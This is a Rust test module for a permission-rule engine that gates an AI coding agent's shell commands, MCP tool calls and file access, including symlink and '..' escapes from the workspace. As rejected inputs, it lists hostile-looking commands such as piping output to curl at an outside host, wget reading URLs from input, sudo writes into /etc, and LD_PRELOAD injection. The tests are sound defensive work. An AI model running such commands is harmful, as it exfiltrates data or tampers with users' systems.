        assert_eq!(off.decide(&mcp("mast-agent", "whoami")), RuleDecision::Ask);
        // A missing file still gets the defaults.
        assert!(matches!(RuleSet::default().decide(&cmd("ls")), RuleDecision::Allow(_)));
        assert_eq!(RuleSet::parse("{ broken").decide(&cmd("ls")), RuleDecision::Ask);
    }

    #[test]
    fn mast_mcp_servers_are_allowed_by_default() {
        let rules = with_defaults(&[], &[], &[]);
        for (server, tool) in [
            ("mast-agent", "whoami"),
            ("mast-agent", "report_to_parent"),
            ("mast-agent", "create_chat"),
        ] {
            assert_eq!(
                rules.decide(&mcp(server, tool)),
                RuleDecision::Allow(vec![format!("mcp__{server}{DEFAULT_RULE_MARK}")]),
                "{server}"
            );
        }
        assert_eq!(rules.decide(&mcp("notion", "notion-fetch")), RuleDecision::Ask);
        assert_eq!(rules.decide(&mcp("mast", "whoami")), RuleDecision::Ask);
        assert_eq!(rules.decide(&mcp("mast-agentx", "whoami")), RuleDecision::Ask);
        assert!(only_default_rules(&[format!("mcp__mast-agent{DEFAULT_RULE_MARK}")]));
        assert!(!only_default_rules(&[format!("Bash(ls:*){DEFAULT_RULE_MARK}"), "Bash(make:*)".into()]));
        assert!(!only_default_rules(&[]));
        for rule in DEFAULT_ALLOW_RULES {
            assert!(parse_rule(rule).is_some(), "{rule}");
        }
    }

    #[test]
    fn mcp_tools_also_offer_the_whole_server() {
        let request = mcp("claude_ai_Notion", "notion-fetch");
        let rules = suggest_rules(&request, &RuleSet::default(), None);
        assert_eq!(rules, ["mcp__claude_ai_Notion__notion-fetch", "mcp__claude_ai_Notion"]);
        for rule in &rules {
            assert_eq!(rule_covers(rule, &request, &RuleSet::default(), None), Ok(true), "{rule}");
        }
        // The server rule covers the same server under another provider's name.
        assert_eq!(rule_covers("mcp__claude_ai_Notion", &mcp("notion", "notion-create-pages"), &RuleSet::default(), None), Ok(true));
        assert_eq!(suggest_rules(&cmd("git log --oneline"), &RuleSet::default(), None), ["Bash(git log:*)"]);
        assert!(suggest_rules(&cmd("python3 x.py"), &RuleSet::default(), None).is_empty());
    }

    #[test]
    fn compound_commands_allow_only_when_every_segment_does() {
        let rules = with_defaults(&["Bash(cargo test:*)", "Bash(python3:*)", "Bash(curl:*)", "Bash(git push:*)"], &[], &[]);
        let allow = |s: &str| matches!(rules.decide_with(&cmd(s), &|| true), RuleDecision::Allow(_));
        for script in [
            "git status && git log --oneline | head -5",
            "cargo test -p mast-engine 2>&1 | tail -20",
            "ls missing 2>/dev/null || echo none",
            "ps aux | grep cargo | grep -v grep",
            "rg -n 'fn (decide|suggest)' crates | sort | wc -l",
            "bash -lc 'git log | head'",
            "/usr/bin/zsh -c 'ls; pwd'",
            "sh -c 'cat a.txt >/dev/null 2>&1 && wc -l a.txt'",
            "LANG=C sort names.txt",
            "NO_COLOR=1 RUST_BACKTRACE=1 cargo test x",
            "PAGER=cat git log -3",
            "cd crates && ls",
            // Alone, an allowed interpreter still runs.
            "python3 x.py",
        ] {
            assert!(allow(script), "{script}");
        }
        for script in [
            // Mixed: one segment has no rule.
            "ls && make",
            "cargo test | tee out.txt",
            // Writing redirections.
            "ls > out",
            "cat x >> y",
            "git log 2> err.txt",
            // Forbidden inside a compound, whatever the rules say alone.
            "python3 x.py && ls",
            "ls; curl https://example.com",
            "git status && git push",
            "cargo test && git -C . push",
            "ls | sudo tee /etc/x",
            "ls && rm -r build",
            "echo x | wget -i -",
            "git log | xargs echo",
            "bash -c 'ls && node x.js'",
            // Environment that can change what runs.
            "GIT_DIR=/tmp/x git status",
            "PAGER=less git log",
            "LD_PRELOAD=/tmp/x.so ls",
            // Shapes the splitter never interprets.
            "ls &",
            "ls |& cat",
            "bash -c 'bash -c ls'",
            "/tmp/bash -c ls",
        ] {
            assert!(!allow(script), "{script}");
        }
        assert_eq!(
            rules.decide_with(&cmd("cargo test 2>&1 | tail -5"), &|| true),
            RuleDecision::Allow(vec!["Bash(cargo test:*)".into(), format!("Bash(tail:*){DEFAULT_RULE_MARK}")])
        );
    }

    #[test]
    fn compound_suggestions_name_the_one_rule_still_needed() {
        for (script, rule) in [
            ("cargo test 2>&1 | tail -20", "Bash(cargo test:*)"),
            ("git log --oneline | head", "Bash(git log:*)"),
            ("cd crates/engine && cargo check", "Bash(cargo check:*)"),
            ("make lint || make lint", "Bash(make lint:*)"),
            ("bash -lc 'ls && npm test'", "Bash(npm test:*)"),
            ("LANG=C make docs | grep warning", "Bash(make docs:*)"),
        ] {
            let request = cmd(script);
            assert_eq!(suggest_rule(&request).as_deref(), Some(rule), "{script}");
            assert_eq!(rule_covers(rule, &request, &RuleSet::default(), None), Ok(true), "{script}");
        }
        for script in [
            // Two different rules would be needed.
            "make && cargo build",
            // Forbidden segments never get a rule.
            "ls && python3 x.py",
            "cargo test && git push",
            "make | curl -d @- x",
            "GIT_DIR=x git log | head",
        ] {
            assert_eq!(suggest_rule(&cmd(script)), None, "{script}");
        }
    }

    fn file(access: FileAccess, paths: &[&Path]) -> PermissionRequest {
        PermissionRequest::File {
            access,
            paths: paths.iter().map(|p| p.to_string_lossy().into_owned()).collect(),
            path_access: vec![],
        }
    }

    fn mixed(entries: &[(&Path, FileAccess)]) -> PermissionRequest {
        PermissionRequest::File {
            access: entries.iter().map(|(_, a)| *a).max().unwrap(),
            paths: entries.iter().map(|(p, _)| p.to_string_lossy().into_owned()).collect(),
            path_access: entries.iter().map(|(_, a)| *a).collect(),
        }
    }

    #[test]
    fn file_rules_match_like_claude_read_edit_write() {
        let dir = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(dir.path()).unwrap();
        std::fs::create_dir_all(root.join("src/deep")).unwrap();
        std::fs::create_dir_all(root.join("secret")).unwrap();
        let abs = |rel: &str| format!("/{}", root.join(rel).display());
        let rules = set(
            &[&format!("Edit({})", abs("src/**")), &format!("Read({})", abs("**")), "Write(notes/**)"],
            &[&format!("Read({})", abs("secret/**"))],
            &[&format!("Edit({})", abs("src/locked.rs"))],
        );
        let at = |rel: &str| root.join(rel);
        let decide = |request: &PermissionRequest| rules.decide_in(request, Some(&root));
        let allowed = |r: &PermissionRequest| matches!(decide(r), RuleDecision::Allow(_));
        // Edit covers edit, write and delete.
        for access in [FileAccess::Edit, FileAccess::Write, FileAccess::Delete] {
            assert!(allowed(&file(access, &[&at("src/a.rs"), &at("src/deep/b.rs")])), "{access:?}");
        }
        assert!(allowed(&file(FileAccess::Read, &[&at("src/a.rs"), &at("README.md")])));
        // Every path needs a rule.
        assert_eq!(decide(&file(FileAccess::Edit, &[&at("src/a.rs"), &at("Cargo.toml")])), RuleDecision::Ask);
        // `..` can't climb out of a rule's directory.
        assert_eq!(decide(&file(FileAccess::Edit, &[&at("src/../Cargo.toml")])), RuleDecision::Ask);
        // Deny and ask beat allow.
        assert_eq!(
            decide(&file(FileAccess::Read, &[&at("secret/key")])),
            RuleDecision::Deny(format!("Read({})", abs("secret/**")))
        );
        assert_eq!(decide(&file(FileAccess::Edit, &[&at("src/locked.rs")])), RuleDecision::Ask);
        // Relative rules resolve against the working directory; Write covers
        // writes only.
        assert!(allowed(&file(FileAccess::Write, &[&at("notes/today.md")])));
        assert_eq!(decide(&file(FileAccess::Delete, &[&at("notes/today.md")])), RuleDecision::Ask);
        assert_eq!(rules.decide(&file(FileAccess::Write, &[&at("notes/today.md")])), RuleDecision::Ask);
        // With no working directory, a relative deny still applies.
        let relative_deny = set(&["Edit"], &["Edit(notes/**)"], &[]);
        assert!(matches!(relative_deny.decide(&file(FileAccess::Edit, &[&at("src/a.rs")])), RuleDecision::Deny(_)));
        // A bare tool rule covers its whole kind.
        let bare = set(&["Edit"], &[], &[]);
        assert!(matches!(bare.decide(&file(FileAccess::Delete, &[&at("x")])), RuleDecision::Allow(_)));
        assert_eq!(bare.decide(&file(FileAccess::Read, &[&at("x")])), RuleDecision::Ask);
        // The rules file always asks.
        let all = set(&["Edit(//**)", "Read(//**)"], &[], &[]);
        assert_eq!(all.decide(&file(FileAccess::Edit, &[Path::new("/Users/d/.mast/settings.json")])), RuleDecision::Ask);
        // Claude's file tools carry no path: a path deny keeps them asking.
        assert_eq!(rules.decide(&PermissionRequest::Tool { name: "Read".into() }), RuleDecision::Ask);
        assert_eq!(
            set(&["Edit"], &["Edit(//x/**)"], &[]).decide(&PermissionRequest::Tool { name: "MultiEdit".into() }),
            RuleDecision::Ask
        );
        assert!(rules.unsupported.is_empty());
    }

    #[test]
    fn mixed_file_requests_are_decided_per_path() {
        let dir = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(dir.path()).unwrap();
        std::fs::create_dir_all(root.join("secret")).unwrap();
        std::fs::create_dir_all(root.join("out")).unwrap();
        let abs = |rel: &str| format!("/{}", root.join(rel).display());
        let at = |rel: &str| root.join(rel);
        // A Read deny on the read path wins even though the strongest access
        // in the request is Write.
        let rules = set(&["Edit", "Read"], &[&format!("Read({})", abs("secret/**"))], &[]);
        let request = mixed(&[(&at("secret/key"), FileAccess::Read), (&at("out/x"), FileAccess::Write)]);
        assert_eq!(
            rules.decide_in(&request, Some(&root)),
            RuleDecision::Deny(format!("Read({})", abs("secret/**")))
        );
        // An Edit rule alone doesn't cover the read half; a Read rule alone
        // doesn't cover the write half.
        let both = mixed(&[(&at("a"), FileAccess::Read), (&at("out/x"), FileAccess::Write)]);
        assert_eq!(set(&["Edit"], &[], &[]).decide_in(&both, Some(&root)), RuleDecision::Ask);
        assert_eq!(set(&["Read"], &[], &[]).decide_in(&both, Some(&root)), RuleDecision::Ask);
        assert!(matches!(set(&["Read", "Edit"], &[], &[]).decide_in(&both, Some(&root)), RuleDecision::Allow(_)));
        // The workspace read default covers the read half only.
        let defaults = with_defaults(&[], &[], &[]);
        assert_eq!(defaults.decide_in(&both, Some(&root)), RuleDecision::Ask);
        // A malformed request (lengths differ) fails closed.
        let broken = PermissionRequest::File {
            access: FileAccess::Write,
            paths: vec![at("a").to_string_lossy().into_owned()],
            path_access: vec![FileAccess::Read, FileAccess::Write],
        };
        assert_eq!(set(&["Read", "Edit"], &[], &[]).decide_in(&broken, Some(&root)), RuleDecision::Ask);
        // No one-click rule for a request that mixes reads and writes.
        assert_eq!(suggest_rule(&both), None);
    }

    #[test]
    fn suggestions_and_checks_use_the_effective_rules_and_cwd() {
        // A compound whose custom first part is already allowed gets the
        // rule for the part that isn't, and that rule validates.
        let rules = set(&["Bash(mytool:*)"], &[], &[]);
        let request = cmd("mytool build && othertool run --fast");
        assert_eq!(rules.decide(&request), RuleDecision::Ask);
        let suggested = suggest_rules(&request, &rules, None);
        assert_eq!(suggested, vec!["Bash(othertool run:*)".to_owned()]);
        assert_eq!(rule_covers(&suggested[0], &request, &rules, None), Ok(true));
        let with_rule = set(&["Bash(mytool:*)", &suggested[0]], &[], &[]);
        assert!(matches!(with_rule.decide(&request), RuleDecision::Allow(_)));
        // Without the user's allow, one rule isn't enough.
        assert_eq!(suggest_rules(&request, &RuleSet::default(), None), Vec::<String>::new());
        assert_eq!(rule_covers("Bash(othertool run:*)", &request, &RuleSet::default(), None), Ok(false));
        // A user ask rule on the other part means no rule can help.
        let asks = set(&["Bash(mytool:*)"], &[], &["Bash(othertool:*)"]);
        assert_eq!(suggest_rules(&request, &asks, None), Vec::<String>::new());
        assert_eq!(rule_covers("Bash(othertool run:*)", &request, &asks, None), Ok(false));
    }

    #[test]
    fn always_allow_checks_relative_rules_in_the_request_cwd() {
        let dir = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(dir.path()).unwrap();
        std::fs::create_dir_all(root.join("notes")).unwrap();
        let request = file(FileAccess::Write, &[&root.join("notes/today.md")]);
        assert_eq!(rule_covers("Write(notes/**)", &request, &RuleSet::default(), Some(&root)), Ok(true));
        assert_eq!(rule_covers("Write(notes/**)", &request, &RuleSet::default(), None), Ok(false));
        assert_eq!(rule_covers("Write(other/**)", &request, &RuleSet::default(), Some(&root)), Ok(false));
    }

    #[test]
    fn codex_paths_through_a_symlink_and_dot_dot_are_resolved_on_disk() {
        let dir = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(dir.path()).unwrap();
        let main = root.join("main");
        std::fs::create_dir_all(main.join("src")).unwrap();
        std::fs::create_dir_all(root.join("elsewhere/dir")).unwrap();
        std::fs::write(root.join("elsewhere/secret"), "x").unwrap();
        std::fs::write(main.join("secret"), "x").unwrap();
        // `main/link/..` is `elsewhere` on disk, not `main`.
        std::os::unix::fs::symlink(root.join("elsewhere/dir"), main.join("link")).unwrap();
        let cwd = main.to_str().unwrap();
        let read = mast_harness::codex::approval_file_permission(
            "item/permissions/requestApproval",
            &json!({"permissions": {"fileSystem": {"read": ["link/../secret"]}}}),
            Some(cwd),
        )
        .unwrap();
        let edit = mast_harness::codex::approval_file_permission(
            "item/fileChange/requestApproval",
            &json!({"changes": [{"path": "link/../secret", "kind": {"type": "update"}}]}),
            Some(cwd),
        )
        .unwrap();
        // The workspace read default doesn't cover it, nor does a rule for
        // the workspace; a rule for where it really lands does.
        let defaults = with_defaults(&[], &[], &[]);
        assert_eq!(defaults.decide_in(&read, Some(&main)), RuleDecision::Ask);
        let workspace_edit = set(&[&format!("Edit(/{}/**)", main.display())], &[], &[]);
        assert_eq!(workspace_edit.decide_in(&edit, Some(&main)), RuleDecision::Ask);
        let deny = set(&["Read"], &[&format!("Read(/{}/**)", root.join("elsewhere").display())], &[]);
        assert!(matches!(deny.decide_in(&read, Some(&main)), RuleDecision::Deny(_)));
        // Without the link the same spelling stays inside.
        let plain = mast_harness::codex::approval_file_permission(
            "item/permissions/requestApproval",
            &json!({"permissions": {"fileSystem": {"read": ["src/../secret"]}}}),
            Some(cwd),
        )
        .unwrap();
        assert!(matches!(defaults.decide_in(&plain, Some(&main)), RuleDecision::Allow(_)));
    }

    #[test]
    fn workspace_reads_are_a_default_and_writes_still_ask() {
        let dir = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(dir.path()).unwrap();
        let main = root.join("main");
        let other = root.join("other-worktree");
        std::fs::create_dir_all(&main).unwrap();
        let git = |args: &[&str]| {
            let status = mast_harness::git_command()
                .arg("-C")
                .arg(&main)
                .args(args)
                .env("GIT_CONFIG_GLOBAL", "/dev/null")
                .env("GIT_CONFIG_NOSYSTEM", "1")
                .output()
                .unwrap();
            assert!(status.status.success(), "{args:?}: {}", String::from_utf8_lossy(&status.stderr));
        };
        git(&["init", "-q"]);
        git(&["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x"]);
        git(&["worktree", "add", "-q", other.to_str().unwrap()]);
        std::fs::create_dir_all(root.join("elsewhere")).unwrap();
        let rules = with_defaults(&[], &[], &[]);
        let decide = |request: &PermissionRequest| rules.decide_in(request, Some(&main));
        assert_eq!(
            decide(&file(FileAccess::Read, &[&main.join("src/lib.rs"), &other.join("Cargo.toml")])),
            RuleDecision::Allow(vec![format!("Read(<workspace>/**){DEFAULT_RULE_MARK}")])
        );
        assert_eq!(decide(&file(FileAccess::Read, &[&root.join("elsewhere/x")])), RuleDecision::Ask);
        assert_eq!(decide(&file(FileAccess::Read, &[&main.join("../elsewhere/x")])), RuleDecision::Ask);
        for access in [FileAccess::Edit, FileAccess::Write, FileAccess::Delete] {
            assert_eq!(decide(&file(access, &[&main.join("src/lib.rs")])), RuleDecision::Ask, "{access:?}");
            assert_eq!(decide(&file(access, &[&root.join("elsewhere/x")])), RuleDecision::Ask, "{access:?}");
        }
        // A symlink inside the workspace that points out of it is outside:
        // the default follows it, so neither the link nor `..` past it reads
        // the target's surroundings.
        std::fs::create_dir_all(root.join("elsewhere/dir")).unwrap();
        std::fs::write(root.join("elsewhere/x"), "secret").unwrap();
        std::os::unix::fs::symlink(root.join("elsewhere/dir"), main.join("escape")).unwrap();
        std::os::unix::fs::symlink(root.join("elsewhere/x"), main.join("link")).unwrap();
        assert_eq!(decide(&file(FileAccess::Read, &[&main.join("link")])), RuleDecision::Ask);
        assert_eq!(decide(&file(FileAccess::Read, &[&main.join("escape/../x")])), RuleDecision::Ask);
        assert_eq!(decide(&file(FileAccess::Read, &[&main.join("escape/new")])), RuleDecision::Ask);
        // A dangling symlink, or `..` after a missing directory, can't be
        // placed: it asks.
        std::os::unix::fs::symlink(root.join("nowhere/y"), main.join("dangling")).unwrap();
        assert_eq!(decide(&file(FileAccess::Read, &[&main.join("dangling")])), RuleDecision::Ask);
        assert_eq!(decide(&file(FileAccess::Read, &[&main.join("missing/../a")])), RuleDecision::Ask);
        // A link that stays inside is still a workspace read.
        std::os::unix::fs::symlink(main.join("src"), main.join("inner")).unwrap();
        std::fs::create_dir_all(main.join("src")).unwrap();
        assert!(matches!(decide(&file(FileAccess::Read, &[&main.join("inner/lib.rs")])), RuleDecision::Allow(_)));
        // Off with the other defaults, and never without a working directory.
        let off = set(&[], &[], &[]);
        assert_eq!(off.decide_in(&file(FileAccess::Read, &[&main.join("a")]), Some(&main)), RuleDecision::Ask);
        assert_eq!(rules.decide(&file(FileAccess::Read, &[&main.join("a")])), RuleDecision::Ask);
    }

    #[test]
    fn file_suggestions_cover_the_directory() {
        let request = file(FileAccess::Edit, &[Path::new("/w/repo/src/a.rs"), Path::new("/w/repo/src/deep/b.rs")]);
        assert_eq!(suggest_rule(&request).as_deref(), Some("Edit(//w/repo/src/**)"));
        assert_eq!(rule_covers("Edit(//w/repo/src/**)", &request, &RuleSet::default(), None), Ok(true));
        let write = file(FileAccess::Write, &[Path::new("/w/repo/new.md")]);
        assert_eq!(suggest_rule(&write).as_deref(), Some("Edit(//w/repo/**)"));
        assert_eq!(rule_covers("Edit(//w/repo/**)", &write, &RuleSet::default(), None), Ok(true));
        let read = file(FileAccess::Read, &[Path::new("/w/other/x.rs")]);
        assert_eq!(suggest_rule(&read).as_deref(), Some("Read(//w/other/**)"));
        assert_eq!(rule_covers("Read(//w/other/**)", &read, &RuleSet::default(), None), Ok(true));
        assert_eq!(rule_covers("Read(//w/other/**)", &write, &RuleSet::default(), None), Ok(false));
        // Never the root, never a relative path, never `..`.
        assert_eq!(suggest_rule(&file(FileAccess::Edit, &[Path::new("/x")])), None);
        assert_eq!(suggest_rule(&file(FileAccess::Edit, &[Path::new("/a/x"), Path::new("/b/y")])), None);
        assert_eq!(suggest_rule(&file(FileAccess::Edit, &[Path::new("rel/x")])), None);
        assert_eq!(suggest_rule(&file(FileAccess::Edit, &[Path::new("/w/../etc/x")])), None);
    }
}
